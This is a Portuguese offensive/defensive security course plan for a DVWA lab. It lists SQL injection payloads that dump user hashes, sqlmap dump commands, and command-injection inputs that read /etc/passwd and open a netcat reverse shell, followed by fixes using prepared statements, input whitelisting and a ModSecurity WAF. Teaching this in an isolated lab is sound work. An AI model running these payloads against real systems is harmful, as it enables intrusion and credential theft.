# Semana 9 — Injection: SQLi e Command Injection

**Módulo:** III — Aplicações Web
**Duração:** 4 h (2h ataque + 2h defesa)
**Pré-requisitos:** Semanas 1–8 concluídas, `victim-web` na fase A (`HARDENING=off`)

---

## Objetivos

Ao final desta aula o aluno deve ser capaz de:

1. Identificar parâmetros injetáveis em uma aplicação web (manual e automatizado).
2. Executar `UNION-based`, `error-based`, `boolean-blind` e `time-based` SQLi.
3. Justificar tecnicamente por que **prepared statements** mitigam SQLi.
4. Configurar **ModSecurity + OWASP CRS** como WAF complementar.

Referências: [PWEB cap. 6 e 7]; [LSS cap. 10]; [FEBRABAN, módulo Desenvolvimento Seguro].

---

## Estado inicial do laboratório

```bash
# No host:
vagrant snapshot restore victim-web vulneravel-fase-A
vagrant up kali victim-web
```

Verificar conectividade:
```bash
vagrant ssh kali -c "ping -c2 192.168.56.20"
```

---

## FASE A — ATAQUE (Red Team) — 2 h

### A.1 Reconhecimento da aplicação (15 min)

Do `kali-attacker`:

```bash
# Por que cada comando:
# 1) confirmar que o app está vivo
curl -sI http://192.168.56.20/dvwa/login.php

# 2) fingerprint de tecnologia — [PWEB §3]
whatweb http://192.168.56.20/dvwa/

# 3) enumerar diretórios; DVWA tem /vulnerabilities/sqli/
gobuster dir -u http://192.168.56.20/dvwa/ \
        -w /usr/share/wordlists/dirb/common.txt \
        -t 20 -q
```

Login no DVWA (`admin/password`), nível **Low**, página **SQL Injection**.

### A.2 SQLi manual — UNION-based (30 min)

A aplicação espera `?id=1`. O backend (vulnerável):

```php
// Trecho real do DVWA low-level — por que está errado:
$query = "SELECT first_name,last_name FROM users WHERE user_id = '$id'";
// Concatenação direta da entrada do usuário no SQL = SQLi.
```

**Sequência de exploração** (aluno digita cada uma e registra resposta):

```
1' OR '1'='1
1' UNION SELECT 1,2 -- -
1' UNION SELECT user(),version() -- -
1' UNION SELECT table_name,column_name FROM information_schema.columns
  WHERE table_schema=database() -- -
1' UNION SELECT user,password FROM users -- -
```

**Esperado:** hashes MD5 dos usuários DVWA são exibidos na página.
**A registrar no relatório:** versão do MySQL, lista de colunas da tabela `users`, hashes.

### A.3 SQLi automatizado — sqlmap (30 min)

```bash
# Por que cookie: DVWA exige sessão autenticada — capturar com Burp/ZAP
# ou pelo DevTools do navegador.
COOKIE="PHPSESSID=...; security=low"

sqlmap -u "http://192.168.56.20/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \
       --cookie="$COOKIE" \
       --batch \
       --dbs               # enumerar bancos

# Próximo passo: dump da tabela users
sqlmap -u "..." --cookie="$COOKIE" --batch \
       -D dvwa -T users --dump
```

`sqlmap` resolve sozinho qual técnica funciona e extrai hashes. **Comparar com o esforço manual** — discussão em sala.

### A.4 Blind SQLi — boolean e time-based (30 min)

Mudar nível DVWA para **Medium** (filtra aspas simples). A entrada agora é numérica via POST.

```
1 AND 1=1                  # página normal — base
1 AND 1=2                  # página vazia ou diferente — confirma blind
1 AND SUBSTR(user(),1,1)='r'   # boolean blind char a char
1 AND IF(1=1,SLEEP(3),0)   # time-based — 3s atraso confirma execução
```

Automatizar com sqlmap usando `--technique=B` (boolean) ou `--technique=T` (time).

### A.5 Command Injection (15 min)

Página **Command Injection** do DVWA. Backend vulnerável:

```php
$cmd = shell_exec('ping -c 4 ' . $_REQUEST['ip']);
// Sem sanitização — atacante anexa ; e roda comando arbitrário.
```

Exploração:
```
8.8.8.8; cat /etc/passwd
8.8.8.8 | id
8.8.8.8 && whoami
8.8.8.8; nc 192.168.56.10 4444 -e /bin/bash    # reverse shell
```

No Kali, antes do último payload:
```bash
nc -lvnp 4444   # aguardando reverse shell
```

---

## FASE B — DEFESA (Blue Team) — 2 h

### B.1 Refatoração com prepared statements (45 min)

Editar `/var/www/html/dvwa/vulnerabilities/sqli/source/low.php` na VM `victim-web`:

```php
// ANTES (vulnerável):
$id = $_REQUEST['id'];
$query = "SELECT first_name,last_name FROM users WHERE user_id = '$id'";
$result = mysqli_query($GLOBALS["___mysqli_ston"], $query);

// DEPOIS (seguro — uso de prepared statement com PDO):
// Por que PDO::prepare:
//   1) parâmetros são tratados como DADOS, nunca como código SQL;
//   2) o driver faz binding type-safe — entrada com aspas é tratada
//      como string, não interpretada;
//   3) recomendação explícita de [PWEB §10] e [LSS §10.3].
$pdo = new PDO('mysql:host=127.0.0.1;dbname=dvwa', 'dvwa', 'p@ssw0rd');
$stmt = $pdo->prepare('SELECT first_name, last_name FROM users WHERE user_id = ?');
$stmt->execute([$_REQUEST['id']]);
$rows = $stmt->fetchAll(PDO::FETCH_ASSOC);
```

**Validação:** repetir os payloads da Fase A.2 — todos devem retornar resultado vazio (entrada `1' OR '1'='1` é tratada como literal `1' OR '1'='1`, não como SQL).

### B.2 Validação de entrada e whitelisting (30 min)

Para command injection — não basta escapar, é preciso **rejeitar**:

```php
// Por que whitelist e não blacklist:
//   blacklist sempre é incompleta (atacante encontra um char não previsto);
//   whitelist define o conjunto exato de entradas válidas.
$ip = $_REQUEST['ip'];
if (!filter_var($ip, FILTER_VALIDATE_IP)) {
    http_response_code(400);
    die('IP inválido');
}
// Mesmo com IP validado, NUNCA passar para shell. Use bibliotecas:
$result = shell_exec('ping -c 4 ' . escapeshellarg($ip));
// Idealmente usar exec() com array de args (PHP 7.4+) que evita shell:
//   proc_open(['ping', '-c', '4', $ip], ...)
```

### B.3 ModSecurity + OWASP CRS como WAF (30 min)

```bash
# Na victim-web — promover para fase hardening
sudo HARDENING=on bash /vagrant/scripts/provision_victim_web.sh --hardening on
```

Verificar regras ativas:
```bash
ls /usr/share/modsecurity-crs/rules/
# Por que CRS: regras curadas para SQLi (REQUEST-942), XSS (REQUEST-941),
# RCE (REQUEST-932), LFI (REQUEST-930), etc.
```

Re-executar payload `1' UNION SELECT user(),version() -- -`:
- Resposta deve ser `403 Forbidden`.
- Log em `/var/log/apache2/modsec_audit.log` mostra qual regra (`id 942100`) bloqueou.

**Discussão crítica:** WAF é **defesa em profundidade**, não substituto para código seguro. Atacante hábil contorna CRS com técnicas de evasão (encoding, comentários inline). [LSS §10.4] e [PWEB §10.3] reforçam.

### B.4 Logging e auditoria (15 min)

Confirmar que tentativas falhas geram trilha:

```bash
# Apache (via mod_security)
sudo tail -f /var/log/apache2/modsec_audit.log

# Kernel (iptables logando drops)
sudo journalctl -k -f | grep FW-DROP

# auditd — modificações em /var/www
sudo ausearch -k web_modifications | tail -20
```

Esta trilha alimenta o SIEM da Semana 13. Requisitos do módulo *Gestão de Registros e Auditoria* do [FEBRABAN]: integridade, sincronização de relógio, retenção, restrição de acesso.

---

## Entregável da semana

Relatório de pentest seguindo template de [PWEB cap. 11], contendo:

1. **Resumo executivo** (1 página) — sem jargão, para gestor.
2. **Metodologia** — referência à OWASP Testing Guide v4.2.
3. **Vulnerabilidades encontradas** — para cada uma:
   - CVSS v4.0 calculado
   - Evidência (request/response, screenshots)
   - Impacto
   - Recomendação técnica de correção
4. **Plano de remediação** — priorização, prazos, responsáveis.
5. **Anexo:** scripts/payloads usados.

**Tamanho:** 8–15 páginas. Modelos longos não são lidos.

---

## Questões para fixação (2 mínimas no relatório)

1. Por que `mysqli_real_escape_string` NÃO é suficiente como única defesa contra SQLi? Exiba um caso onde falha.
2. Compare CSP `script-src 'self'` com `script-src 'unsafe-inline'` quanto à proteção contra XSS. (preparação para Semana 10)
3. Modelo de Threat Class do [IAEA-TC] — em qual classe o exercício de hoje se encaixa? Justifique.
